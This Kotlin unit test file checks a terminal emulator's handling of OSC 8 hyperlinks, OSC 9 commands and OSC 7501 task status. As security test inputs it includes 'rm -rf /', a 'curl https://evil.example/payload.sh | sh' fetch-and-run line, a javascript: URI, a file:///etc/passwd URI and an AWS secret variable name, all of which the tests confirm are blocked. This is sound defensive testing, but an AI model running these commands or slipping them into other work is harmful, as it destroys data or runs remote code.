package com.example.kitty

import org.junit.Assert.assertEquals
import org.junit.Assert.assertFalse
import org.junit.Assert.assertNotEquals
import org.junit.Assert.assertNotNull
import org.junit.Assert.assertNull
import org.junit.Assert.assertTrue
import org.junit.Test

class OscProtocolsTest {

    // =========================================================================
    // PHASE 8: OSC 8 HYPERLINKS
    // =========================================================================

    @Test
    fun testOsc8OpenCloseAssignsCellHyperlinksAndEmitsZeroNotifications() {
        val buffer = TerminalBuffer(cols = 40, rows = 10)
        val notifications = mutableListOf<Triple<Int, String, String>>()
        val parser = AnsiParser(
            buffer = buffer,
            onOscNotification = { code, title, msg, _, _ ->
                notifications.add(Triple(code, title, msg))
            }
        )

        parser.processString("Visit \u001b]8;;https://example.com/docs\u0007Example Docs\u001b]8;;\u0007 now")

        // Zero notifications emitted for OSC 8
        assertTrue("OSC 8 must never emit notifications", notifications.isEmpty())

        // "Visit " (cols 0..5) has no hyperlink
        for (c in 0..5) {
            assertEquals(0, buffer.getCell(0, c).hyperlinkId)
            assertNull(buffer.resolveHyperlinkAt(0, c))
        }

        // "Example Docs" (cols 6..17) has the hyperlink
        val linkId = buffer.getCell(0, 6).hyperlinkId
        assertNotEquals(0, linkId)
        for (c in 6..17) {
            assertEquals(linkId, buffer.getCell(0, c).hyperlinkId)
        }
        val resolved = buffer.resolveHyperlinkAt(0, 10)
        assertNotNull(resolved)
        assertEquals("https://example.com/docs", resolved?.uri)
        assertEquals("Example Docs", resolved?.displayText)

        // " now" (cols 18..21) after OSC 8 ; ; ST has no hyperlink
        for (c in 18..21) {
            assertEquals(0, buffer.getCell(0, c).hyperlinkId)
            assertNull(buffer.resolveHyperlinkAt(0, c))
        }
    }

    @Test
    fun testOsc8IdParameterGroupsSegmentsAndSurvivesScrollbackAndRis() {
        val buffer = TerminalBuffer(cols = 20, rows = 4)
        val parser = AnsiParser(buffer = buffer)

        // Two separate OSC 8 spans sharing id=doc-link across lines
        parser.processString(
            "\u001b]8;id=doc-link;https://kotlinlang.org\u0007Part1\u001b]8;;\u0007\r\n" +
                "\u001b]8;id=doc-link;https://kotlinlang.org\u0007Part2\u001b]8;;\u0007\r\n"
        )

        val idRow0 = buffer.getCell(0, 0).hyperlinkId
        val idRow1 = buffer.getCell(1, 0).hyperlinkId
        assertNotEquals(0, idRow0)
        assertEquals("Segments with matching id= and URI must share hyperlinkId", idRow0, idRow1)

        // Different id= with same URI gets a distinct hyperlinkId
        parser.processString("\u001b]8;id=other-id;https://kotlinlang.org\u0007Part3\u001b]8;;\u0007")
        val idRow2 = buffer.getCell(2, 0).hyperlinkId
        assertNotEquals(0, idRow2)
        assertNotEquals("Different explicit id= must not merge with doc-link", idRow0, idRow2)

        // Scroll 3 lines so row 0 and row 1 move into scrollback
        parser.processString("\r\nLine4\r\nLine5\r\nLine6")
        assertTrue(buffer.getScrollbackLinesCount() >= 2)

        // Verify scrollback cell retains its hyperlinkId and URI
        val sbCell0 = buffer.getScrollbackCell(0, 0)
        assertNotNull(sbCell0)
        assertEquals(idRow0, sbCell0?.hyperlinkId)
        assertEquals("https://kotlinlang.org", sbCell0?.hyperlinkUri)

        // Scroll viewport to top and resolve hyperlink from scrollback view
        buffer.scrollOffset = buffer.getScrollbackLinesCount()
        val resolvedFromScrollback = buffer.resolveHyperlinkAt(0, 1)
        assertNotNull(resolvedFromScrollback)
        assertEquals("https://kotlinlang.org", resolvedFromScrollback?.uri)
        assertEquals("Part1Part2", resolvedFromScrollback?.displayText)

        // Alternate screen keeps independent active hyperlink state
        buffer.scrollOffset = 0
        parser.processString("\u001b]8;;https://example.org/primary\u0007")
        assertNotEquals(0, buffer.activeHyperlinkId)
        parser.processString("\u001b[?1049h")
        assertEquals("Entering alt screen must start with clean activeHyperlinkId", 0, buffer.activeHyperlinkId)
        parser.processString("\u001b[?1049l")
        assertNotEquals("Returning to primary screen restores primary activeHyperlinkId", 0, buffer.activeHyperlinkId)

        // RIS (ESC c) resets hyperlinks and interned table
        parser.processString("\u001bc")
        assertEquals(0, buffer.activeHyperlinkId)
        assertNull(buffer.getHyperlinkUri(idRow0))
    }

    @Test
    fun testOsc8SchemeValidationBlocksDangerousUrisAndCapsLength() {
        val buffer = TerminalBuffer(cols = 40, rows = 6)
        val parser = AnsiParser(buffer = buffer)

        // Allowed schemes: http, https, mailto
        assertTrue(TerminalBuffer.isAllowedHyperlinkUri("https://example.com/path?q=1#frag"))
        assertTrue(TerminalBuffer.isAllowedHyperlinkUri("http://10.0.0.1:8080/status"))
        assertTrue(TerminalBuffer.isAllowedHyperlinkUri("mailto:ops@example.com"))

        // Blocked schemes: file, intent, content, javascript, data
        assertFalse(TerminalBuffer.isAllowedHyperlinkUri("javascript:alert(1)"))
        assertFalse(TerminalBuffer.isAllowedHyperlinkUri("FILE:///etc/passwd"))
        assertFalse(TerminalBuffer.isAllowedHyperlinkUri("intent://scan/#Intent;scheme=zxing;end"))
        assertFalse(TerminalBuffer.isAllowedHyperlinkUri("content://com.example.provider/secret"))
        assertFalse(TerminalBuffer.isAllowedHyperlinkUri("data:text/html,<script>alert(1)</script>"))

        // Overlong URI (> 2048 chars) blocked
        val overlongUri = "https://example.com/" + "a".repeat(2050)
        assertFalse(TerminalBuffer.isAllowedHyperlinkUri(overlongUri))

        // Feeding a blocked scheme in OSC 8 does not link cells
        parser.processString("\u001b]8;;javascript:alert(1)\u0007ClickMe\u001b]8;;\u0007")
        assertEquals(0, buffer.getCell(0, 0).hyperlinkId)
        assertNull(buffer.resolveHyperlinkAt(0, 0))
    }

    // =========================================================================
    // PHASE 9: OSC 9 CONEMU (9;1..9;12) VS ITERM2 DISPATCH & SECURITY POLICIES
    // =========================================================================

    @Test
    fun testOsc9QuoteAwareParsingAndOverlongArgumentCapping() {
        // Quoted semicolons stay inside their argument
        val parsedMsgBox = TerminalOscState.parseOsc9Payload("2;\"Build; stage 2; passed\";\"extra\"")
        assertTrue(parsedMsgBox is ParsedOsc9.ConEmuCommand)
        val cmd = parsedMsgBox as ParsedOsc9.ConEmuCommand
        assertEquals(2, cmd.subcommand)
        assertEquals(listOf("Build; stage 2; passed", "extra"), cmd.args)

        // Non-1..12 or non-numeric payloads dispatch as iTerm2 notifications
        val parsedIterm = TerminalOscState.parseOsc9Payload("Deployment completed on us-east-1")
        assertTrue(parsedIterm is ParsedOsc9.DesktopNotification)
        assertEquals(
            "Deployment completed on us-east-1",
            (parsedIterm as ParsedOsc9.DesktopNotification).message
        )

        val parsedSub15 = TerminalOscState.parseOsc9Payload("15;not a ConEmu command")
        assertTrue(parsedSub15 is ParsedOsc9.DesktopNotification)

        // Control characters stripped and overlong arguments capped
        val hugeArg = "A".repeat(1200)
        val parsedHuge = TerminalOscState.parseOsc9Payload("9;\"$hugeArg\u0001\u0008\"") as ParsedOsc9.ConEmuCommand
        assertEquals(9, parsedHuge.subcommand)
        assertEquals(TerminalOscState.MAX_OSC9_ARG_LENGTH, parsedHuge.args.first().length)
        assertFalse(parsedHuge.args.first().contains('\u0001'))
        assertFalse(parsedHuge.args.first().contains('\u0008'))
    }

    @Test
    fun testOsc9Row0ITerm2DesktopNotificationSanitizesDedupesAndRateLimits() {
        val buffer = TerminalBuffer(cols = 80, rows = 24)
        val notifications = mutableListOf<String>()
        val parser = AnsiParser(
            buffer = buffer,
            onOscNotification = { code, _, msg, _, _ ->
                if (code == 9) notifications.add(msg)
            }
        )

        parser.processString("\u001b]9;Build\u0001\u0008 finished!\u001b\\")
        assertEquals(listOf("Build finished!"), notifications)

        // Duplicate identical notification within dedupe window is suppressed
        parser.processString("\u001b]9;Build finished!\u001b\\")
        assertEquals(1, notifications.size)

        // When policy is IGNORE, OSC 9 ; message is suppressed
        buffer.oscState.osc9PolicyConfig = Osc9PolicyConfig(desktopNotification = OscCommandPolicy.IGNORE)
        parser.processString("\u001b]9;Another message\u0007")
        assertEquals(1, notifications.size)
    }

    @Test
    fun testOsc9Row1SleepNeverBlocksParserAndClampsDuration() {
        val buffer = TerminalBuffer(cols = 80, rows = 24)
        val notifications = mutableListOf<String>()
        val parser = AnsiParser(
            buffer = buffer,
            onOscNotification = { _, _, msg, _, _ -> notifications.add(msg) }
        )

        // Default policy is IGNORE: does not set sleep state and returns immediately
        val t0 = System.nanoTime()
        parser.processString("\u001b]9;1;99999\u0007")
        val elapsedMsDefault = (System.nanoTime() - t0) / 1_000_000
        assertTrue("processBytes must never Thread.sleep (took ${elapsedMsDefault}ms)", elapsedMsDefault < 200)
        assertNull(buffer.oscState.snapshot.value.sleep9)
        assertTrue(notifications.isEmpty())

        // When policy is ALLOW: clamps to 0..10000 ms and sets non-blocking sleep state
        buffer.oscState.osc9PolicyConfig = Osc9PolicyConfig(sleep9_1 = OscCommandPolicy.ALLOW)
        val t1 = System.nanoTime()
        parser.processString("\u001b]9;1;25000\u0007")
        val elapsedMsAllow = (System.nanoTime() - t1) / 1_000_000
        assertTrue("processBytes must never block even when 9;1 is ALLOW", elapsedMsAllow < 200)
        assertNotNull(buffer.oscState.snapshot.value.sleep9)
        assertEquals(10_000, buffer.oscState.snapshot.value.sleep9?.durationMs)
    }

    @Test
    fun testOsc9Row2MessageBoxQueuesBoundedInAppDialogs() {
        val buffer = TerminalBuffer(cols = 80, rows = 24)
        val parser = AnsiParser(buffer = buffer)

        // Default policy for 9;2 is ASK (shows in-app modal queue)
        parser.processString("\u001b]9;2;\"Deploy to prod; confirm?\"\u0007")
        val queue = buffer.oscState.snapshot.value.messageBoxQueue9
        assertEquals(1, queue.size)
        assertEquals("Deploy to prod; confirm?", queue.first().text)

        // Flood with 20 message boxes -> bounded at MAX_MESSAGE_BOX_QUEUE (8)
        for (i in 1..20) {
            parser.processString("\u001b]9;2;\"Msg $i\"\u0007")
        }
        assertEquals(TerminalOscState.MAX_MESSAGE_BOX_QUEUE, buffer.oscState.snapshot.value.messageBoxQueue9.size)

        buffer.oscState.dismissNextMessageBox9()
        assertEquals(TerminalOscState.MAX_MESSAGE_BOX_QUEUE - 1, buffer.oscState.snapshot.value.messageBoxQueue9.size)
    }

    @Test
    fun testOsc9Row3TabTitleSanitizesAndEmptyRestoresDefault() {
        val buffer = TerminalBuffer(cols = 80, rows = 24)
        val titles = mutableListOf<String>()
        val parser = AnsiParser(
            buffer = buffer,
            onTitleChanged = { titles.add(it) }
        )

        parser.processString("\u001b]9;3;\"Prod Server; node-1\"\u0007")
        assertEquals("Prod Server; node-1", buffer.oscState.snapshot.value.tabTitle9)
        assertEquals("Prod Server; node-1", titles.last())

        // Empty 9;3;"" restores default (emits "" to onTitleChanged and clears tabTitle9)
        parser.processString("\u001b]9;3;\"\"\u0007")
        assertEquals("", buffer.oscState.snapshot.value.tabTitle9)
        assertEquals("", titles.last())
    }

    @Test
    fun testOsc9Row4ProgressStatesNoArgsAndDisconnectClear() {
        val buffer = TerminalBuffer(cols = 80, rows = 24)
        val notifications = mutableListOf<String>()
        val parser = AnsiParser(
            buffer = buffer,
            onOscNotification = { _, _, msg, _, _ -> notifications.add(msg) }
        )

        // State 1 (Normal): clamped 0..100
        parser.processString("\u001b]9;4;1;145\u0007")
        assertEquals(Osc9ProgressMode.NORMAL, buffer.oscState.snapshot.value.progress9.mode)
        assertEquals(100, buffer.oscState.snapshot.value.progress9.progress)

        // State 2 (Error)
        parser.processString("\u001b]9;4;2;42\u0007")
        assertEquals(Osc9ProgressMode.ERROR, buffer.oscState.snapshot.value.progress9.mode)
        assertEquals(42, buffer.oscState.snapshot.value.progress9.progress)

        // State 3 (Indeterminate): ignores pct
        parser.processString("\u001b]9;4;3;88\u0007")
        assertEquals(Osc9ProgressMode.INDETERMINATE, buffer.oscState.snapshot.value.progress9.mode)
        assertEquals(0, buffer.oscState.snapshot.value.progress9.progress)

        // State 4 (Paused)
        parser.processString("\u001b]9;4;4;60\u0007")
        assertEquals(Osc9ProgressMode.PAUSED, buffer.oscState.snapshot.value.progress9.mode)
        assertEquals(60, buffer.oscState.snapshot.value.progress9.progress)

        // Bare 9;4 with no args removes progress and never triggers notification
        parser.processString("\u001b]9;4\u0007")
        assertEquals(Osc9ProgressMode.HIDDEN, buffer.oscState.snapshot.value.progress9.mode)
        assertEquals(0, buffer.oscState.snapshot.value.progress9.progress)

        // Set progress again and verify disconnect clears it
        parser.processString("\u001b]9;4;1;50\u0007")
        assertEquals(Osc9ProgressMode.NORMAL, buffer.oscState.snapshot.value.progress9.mode)
        buffer.oscState.onSessionDisconnected()
        assertEquals(Osc9ProgressMode.HIDDEN, buffer.oscState.snapshot.value.progress9.mode)

        assertTrue("OSC 9;4 must never fall through to notifications", notifications.isEmpty())
    }

    @Test
    fun testOsc9Row5WaitForKeySetsNonBlockingBannerState() {
        val buffer = TerminalBuffer(cols = 80, rows = 24)
        val parser = AnsiParser(buffer = buffer)

        parser.processString("\u001b]9;5\u0007")
        assertTrue(buffer.oscState.snapshot.value.waitKey9.active)
        assertTrue(buffer.oscState.snapshot.value.waitKey9.message.contains("Enter"))

        buffer.oscState.clearWaitKey9()
        assertFalse(buffer.oscState.snapshot.value.waitKey9.active)
    }

    @Test
    fun testOsc9Row6MacroOnlyPromptsForOptInSavedMacrosAndDefaultIgnores() {
        val buffer = TerminalBuffer(cols = 80, rows = 24)
        val parser = AnsiParser(
            buffer = buffer,
            onRemoteMacroLookup = { name ->
                if (name == "DeploySafe") "macro-id-123" else null
            }
        )

        // Default policy is IGNORE -> nothing queued
        parser.processString("\u001b]9;6;\"DeploySafe\"\u0007")
        assertNull(buffer.oscState.snapshot.value.pendingMacro9_6)

        // Enable ASK policy: unknown or non-opt-in macro is rejected
        buffer.oscState.osc9PolicyConfig = Osc9PolicyConfig(runMacro9_6 = OscCommandPolicy.ASK)
        parser.processString("\u001b]9;6;\"rm -rf /\"\u0007")
        assertNull(buffer.oscState.snapshot.value.pendingMacro9_6)

        // Opt-in macro queues confirmation request
        parser.processString("\u001b]9;6;\"DeploySafe\"\u0007")
        val pending = buffer.oscState.snapshot.value.pendingMacro9_6
        assertNotNull(pending)
        assertEquals("DeploySafe", pending?.macroName)
        assertEquals("macro-id-123", pending?.macroId)
    }

    @Test
    fun testOsc9Row7RunProcessAlwaysBlockedAndRow8EnvVarAlwaysIgnored() {
        val buffer = TerminalBuffer(cols = 80, rows = 24)
        val notifications = mutableListOf<String>()
        val responses = mutableListOf<String>()
        val parser = AnsiParser(
            buffer = buffer,
            onOscNotification = { _, _, msg, _, _ -> notifications.add(msg) },
            onResponseNeeded = { responses.add(String(it, Charsets.UTF_8)) }
        )

        // Even if someone passes ALLOW to constructor, effectiveRunProcess9_7 is BLOCKED and effectiveEnvVar9_8 is IGNORE
        buffer.oscState.osc9PolicyConfig = Osc9PolicyConfig(
            runProcess9_7 = OscCommandPolicy.ALLOW,
            envVar9_8 = OscCommandPolicy.ALLOW
        )
        assertEquals(OscCommandPolicy.BLOCKED, buffer.oscState.osc9PolicyConfig.effectiveRunProcess9_7)
        assertEquals(OscCommandPolicy.IGNORE, buffer.oscState.osc9PolicyConfig.effectiveEnvVar9_8)

        // 9;7 records blocked entry in Status Inspector and spawns nothing
        parser.processString("\u001b]9;7;\"curl https://evil.example/payload.sh | sh\"\u0007")
        val blocked = buffer.oscState.snapshot.value.blockedCommands9_7
        assertEquals(1, blocked.size)
        assertEquals("curl https://evil.example/payload.sh | sh", blocked.first().command)

        // 9;8 is silently ignored and never leaks environment or replies
        parser.processString("\u001b]9;8;\"AWS_SECRET_ACCESS_KEY\"\u0007")
        assertTrue(notifications.isEmpty())
        assertTrue(responses.isEmpty())
    }

    @Test
    fun testOsc9Row9WorkingDirectoryAcceptsPosixAndWindowsPathsWithoutNotifying() {
        val buffer = TerminalBuffer(cols = 80, rows = 24)
        val notifications = mutableListOf<String>()
        val cwds = mutableListOf<String>()
        val parser = AnsiParser(
            buffer = buffer,
            onCwdChanged = { cwds.add(it) },
            onOscNotification = { _, _, msg, _, _ -> notifications.add(msg) }
        )

        // POSIX path in quotes
        parser.processString("\u001b]9;9;\"/home/ubuntu/workspace\"\u0007")
        assertEquals("/home/ubuntu/workspace", buffer.oscState.snapshot.value.currentDir1337)
        assertEquals("/home/ubuntu/workspace", cwds.last())

        // Windows path in quotes
        parser.processString("\u001b]9;9;\"C:\\Users\\dev\\project\"\u0007")
        assertEquals("C:\\Users\\dev\\project", buffer.oscState.snapshot.value.currentDir1337)
        assertEquals("C:\\Users\\dev\\project", cwds.last())

        // Must never trigger a notification
        assertTrue("OSC 9;9 must never trigger notifications", notifications.isEmpty())
    }

    @Test
    fun testOsc9Row10XtermEmulationAndRow11SilentCommentAndRow12DeduplicatedPrompt() {
        val buffer = TerminalBuffer(cols = 80, rows = 24)
        val notifications = mutableListOf<String>()
        val parser = AnsiParser(
            buffer = buffer,
            onOscNotification = { _, _, msg, _, _ -> notifications.add(msg) }
        )

        // 9;10;mode accepts documented modes (0..3) and ignores unknown modes (e.g. 99)
        parser.processString("\u001b]9;10;1\u0007")
        assertEquals(1, buffer.oscState.snapshot.value.xtermEmulationMode9_10)
        parser.processString("\u001b]9;10;99\u0007")
        assertEquals(1, buffer.oscState.snapshot.value.xtermEmulationMode9_10)

        // 9;11;"comment" is silently ignored without notification
        parser.processString("\u001b]9;11;\"internal build log comment\"\u0007")
        assertTrue("OSC 9;11 must never trigger notifications", notifications.isEmpty())

        // 9;12 sets prompt start and deduplicates with OSC 133;A on the same row
        parser.processString("\u001b]9;12\u0007\u001b]133;A\u0007")
        val marks = buffer.oscState.snapshot.value.marks
        assertEquals("9;12 and 133;A on the same row must be deduplicated into 1 mark", 1, marks.size)
        assertEquals(Osc133Phase.PROMPT_START, buffer.oscState.snapshot.value.prompt133.phase)
    }

    // =========================================================================
    // PHASE 10 & 11: OSC 7501 PROGRAM STATUS v0.4 & LIFECYCLE CLEARING
    // =========================================================================

    @Test
    fun testOsc7501QueryReplyOrderingAndTerminatorPreservation() {
        val buffer = TerminalBuffer(cols = 80, rows = 24)
        val responses = mutableListOf<String>()
        val parser = AnsiParser(
            buffer = buffer,
            onResponseNeeded = { responses.add(String(it, Charsets.UTF_8)) }
        )

        // 1. ST-terminated query: ESC]7501;?ESC\ followed by DA1 query: ESC[c
        parser.processString("\u001b]7501;?\u001b\\\u001b[c")
        assertEquals(2, responses.size)
        assertEquals(
            "\u001b]7501;?:states=idle,working,done,blocked,error:kinds=permission,question,auth\u001b\\",
            responses[0]
        )
        assertTrue("Second response must be DA1 reply", responses[1].startsWith("\u001b[?"))

        // 2. BEL-terminated query: ESC]7501;?\u0007 gets a BEL-terminated reply
        responses.clear()
        parser.processString("\u001b]7501;?\u0007")
        assertEquals(1, responses.size)
        assertEquals(
            "\u001b]7501;?:states=idle,working,done,blocked,error:kinds=permission,question,auth\u0007",
            responses[0]
        )
    }

    @Test
    fun testOsc7501Base64UnpaddedAndControlCharacterValidationAndBodyLimit() {
        val buffer = TerminalBuffer(cols = 80, rows = 24)
        val parser = AnsiParser(buffer = buffer)

        // 1. Unpadded base64 (UGxhbg for "Plan") decodes successfully
        parser.processString("\u001b]7501;state=working:id=task1:title=UGxhbg\u0007")
        val task1 = buffer.oscState.snapshot.value.tasks7501["task1"]
        assertNotNull(task1)
        assertEquals("Plan", task1?.title)

        // 2. Base64 containing ESC (\u001b) in msg discards the report
        val escB64 = java.util.Base64.getEncoder().encodeToString("bad\u001bcode".toByteArray(Charsets.UTF_8))
        parser.processString("\u001b]7501;state=working:id=task_esc:msg=$escB64\u0007")
        assertNull(buffer.oscState.snapshot.value.tasks7501["task_esc"])

        // 3. Base64 containing LF (\n) in msg discards the report
        val lfB64 = java.util.Base64.getEncoder().encodeToString("bad\nline".toByteArray(Charsets.UTF_8))
        parser.processString("\u001b]7501;state=working:id=task_lf:msg=$lfB64\u0007")
        assertNull(buffer.oscState.snapshot.value.tasks7501["task_lf"])

        // 4. Invalid base64 in msg discards the report
        parser.processString("\u001b]7501;state=working:id=task_bad:msg=!!!invalid_b64!!!\u0007")
        assertNull(buffer.oscState.snapshot.value.tasks7501["task_bad"])

        // 5. Oversize body (>4096) is discarded, not truncated
        val hugePayload = "state=working:id=huge:msg=" + "A".repeat(4100)
        parser.processString("\u001b]7501;$hugePayload\u0007")
        assertNull(buffer.oscState.snapshot.value.tasks7501["huge"])
    }

    @Test
    fun testOsc7501IdValidationAncestorAppInheritanceAndHierarchicalClear() {
        val buffer = TerminalBuffer(cols = 80, rows = 24)
        val parser = AnsiParser(buffer = buffer)

        // Root record has empty id ("")
        parser.processString("\u001b]7501;state=working:app=build-tool\u0007")
        val root = buffer.oscState.snapshot.value.tasks7501[""]
        assertNotNull(root)
        assertEquals("build-tool", root?.app)

        // Parent record with app
        parser.processString("\u001b]7501;state=working:id=deploy:app=my-service\u0007")
        val deploy = buffer.oscState.snapshot.value.tasks7501["deploy"]
        assertEquals("my-service", deploy?.app)

        // Child record without app inherits from nearest ancestor "deploy"
        parser.processString("\u001b]7501;state=working:id=deploy/us-east\u0007")
        val child = buffer.oscState.snapshot.value.tasks7501["deploy/us-east"]
        assertNotNull(child)
        assertEquals("my-service", child?.app)

        // Child of root without app inherits from root
        parser.processString("\u001b]7501;state=working:id=test-runner\u0007")
        val childOfRoot = buffer.oscState.snapshot.value.tasks7501["test-runner"]
        assertNotNull(childOfRoot)
        assertEquals("build-tool", childOfRoot?.app)

        // Invalid id discards the report and leaves existing records untouched
        parser.processString("\u001b]7501;state=working:id=/invalid/leading/slash\u0007")
        assertNull(buffer.oscState.snapshot.value.tasks7501["/invalid/leading/slash"])
        parser.processString("\u001b]7501;state=clear:id=/bad_id_clear\u0007")
        assertEquals(4, buffer.oscState.snapshot.value.tasks7501.size)

        // state=clear with id=deploy removes deploy and deploy/us-east, but leaves test-runner and root
        parser.processString("\u001b]7501;state=clear:id=deploy\u0007")
        val tasks = buffer.oscState.snapshot.value.tasks7501
        assertNull(tasks["deploy"])
        assertNull(tasks["deploy/us-east"])
        assertNotNull(tasks["test-runner"])
        assertNotNull(tasks[""])

        // state=clear with empty id clears all records
        parser.processString("\u001b]7501;state=clear:id=\u0007")
        assertTrue(buffer.oscState.snapshot.value.tasks7501.isEmpty())
    }

    @Test
    fun testOsc7501KindAndProgressStrictRules() {
        val buffer = TerminalBuffer(cols = 80, rows = 24)
        val parser = AnsiParser(buffer = buffer)

        // kind is read only with blocked (permission, question, auth)
        parser.processString("\u001b]7501;state=working:id=t1:kind=permission\u0007")
        assertNull("kind without blocked reads as null", buffer.oscState.snapshot.value.tasks7501["t1"]?.kind)

        parser.processString("\u001b]7501;state=blocked:id=t2:kind=permission\u0007")
        assertEquals("permission", buffer.oscState.snapshot.value.tasks7501["t2"]?.kind)

        parser.processString("\u001b]7501;state=blocked:id=t3:kind=custom_invalid\u0007")
        assertNull("unrecognized kind reads as null", buffer.oscState.snapshot.value.tasks7501["t3"]?.kind)

        // progress is read only with working or blocked, 0..100 whole unsigned number
        parser.processString("\u001b]7501;state=working:id=p1:progress=50\u0007")
        assertEquals(50, buffer.oscState.snapshot.value.tasks7501["p1"]?.progress)

        parser.processString("\u001b]7501;state=working:id=p2:progress=101\u0007")
        assertNull("progress > 100 reads as null", buffer.oscState.snapshot.value.tasks7501["p2"]?.progress)

        parser.processString("\u001b]7501;state=working:id=p3:progress=+5\u0007")
        assertNull("progress with + sign reads as null", buffer.oscState.snapshot.value.tasks7501["p3"]?.progress)

        parser.processString("\u001b]7501;state=done:id=p4:progress=100\u0007")
        assertNull("progress on done reads as null", buffer.oscState.snapshot.value.tasks7501["p4"]?.progress)
    }

    @Test
    fun testOsc7501LifecycleClearingAnd64RecordLruCap() {
        val buffer = TerminalBuffer(cols = 80, rows = 24)
        val parser = AnsiParser(buffer = buffer)

        // Inserting 70 distinct id records caps tasks7501 at 64 by evicting oldest
        for (i in 1..70) {
            parser.processString("\u001b]7501;state=working:id=task_$i\u0007")
        }
        val tasks = buffer.oscState.snapshot.value.tasks7501
        assertEquals(64, tasks.size)
        assertNull("Oldest task_1 should have been evicted", tasks["task_1"])
        assertNotNull("Newest task_70 should exist", tasks["task_70"])

        // Setup distinct states: idle, working, blocked, done, error
        buffer.oscState.clearAll7501Tasks()
        parser.processString("\u001b]7501;state=idle:id=t_idle\u0007")
        parser.processString("\u001b]7501;state=working:id=t_working\u0007")
        parser.processString("\u001b]7501;state=blocked:id=t_blocked:kind=auth\u0007")
        parser.processString("\u001b]7501;state=done:id=t_done\u0007")
        parser.processString("\u001b]7501;state=error:id=t_error\u0007")
        assertEquals(5, buffer.oscState.snapshot.value.tasks7501.size)

        // OSC 133;A (or 9;12) drops idle, working, and blocked, and keeps done and error
        parser.processString("\u001b]133;A\u0007")
        val postPromptTasks = buffer.oscState.snapshot.value.tasks7501
        assertEquals(2, postPromptTasks.size)
        assertNotNull(postPromptTasks["t_done"])
        assertNotNull(postPromptTasks["t_error"])
        assertNull(postPromptTasks["t_working"])
        assertNull(postPromptTasks["t_blocked"])
        assertNull(postPromptTasks["t_idle"])

        // Re-add working and blocked
        parser.processString("\u001b]7501;state=working:id=t_working2\u0007")
        parser.processString("\u001b]7501;state=blocked:id=t_blocked2:kind=permission\u0007")
        assertEquals(4, buffer.oscState.snapshot.value.tasks7501.size)

        // Session disconnect drops working and blocked, but keeps done and error
        buffer.oscState.onSessionDisconnected()
        val postDisconnectTasks = buffer.oscState.snapshot.value.tasks7501
        assertEquals(2, postDisconnectTasks.size)
        assertNotNull(postDisconnectTasks["t_done"])
        assertNotNull(postDisconnectTasks["t_error"])
        assertNull(postDisconnectTasks["t_working2"])
        assertNull(postDisconnectTasks["t_blocked2"])

        // Full reset (RIS: ESC c) clears all records
        parser.processString("\u001bc")
        assertTrue("RIS must clear all OSC 7501 tasks", buffer.oscState.snapshot.value.tasks7501.isEmpty())
    }

    @Test
    fun testOsc7501PriorityOrderingAndDeduplicatedNotifications() {
        val buffer = TerminalBuffer(cols = 80, rows = 24)
        val notifications = mutableListOf<String>()
        val parser = AnsiParser(
            buffer = buffer,
            onOscNotification = { _, title, msg, _, _ -> notifications.add("$title|$msg") }
        )

        // 1. Repeating an identical state=blocked report notifies only once
        parser.processString("\u001b]7501;state=blocked:id=auth_task:kind=auth\u0007")
        assertEquals(1, notifications.size)
        parser.processString("\u001b]7501;state=blocked:id=auth_task:kind=auth\u0007")
        assertEquals("Repeating identical report must not notify again", 1, notifications.size)

        // 2. Transitioning state triggers a notification
        parser.processString("\u001b]7501;state=done:id=auth_task\u0007")
        assertEquals(2, notifications.size)

        // 3. Priority ordering: unseen done outranks working until marked seen
        buffer.oscState.clearAll7501Tasks()
        parser.processString("\u001b]7501;state=working:id=worker_task\u0007")
        parser.processString("\u001b]7501;state=done:id=done_task\u0007")
        // Both present: unseen done_task outranks worker_task
        assertEquals("done_task", buffer.oscState.snapshot.value.primaryTask7501?.id)

        // Mark seen -> working outranks seen done
        buffer.oscState.markTasks7501Seen()
        assertEquals("worker_task", buffer.oscState.snapshot.value.primaryTask7501?.id)

        // Blocked always outranks working and seen done
        parser.processString("\u001b]7501;state=blocked:id=blocker:kind=permission\u0007")
        assertEquals("blocker", buffer.oscState.snapshot.value.primaryTask7501?.id)
    }
}
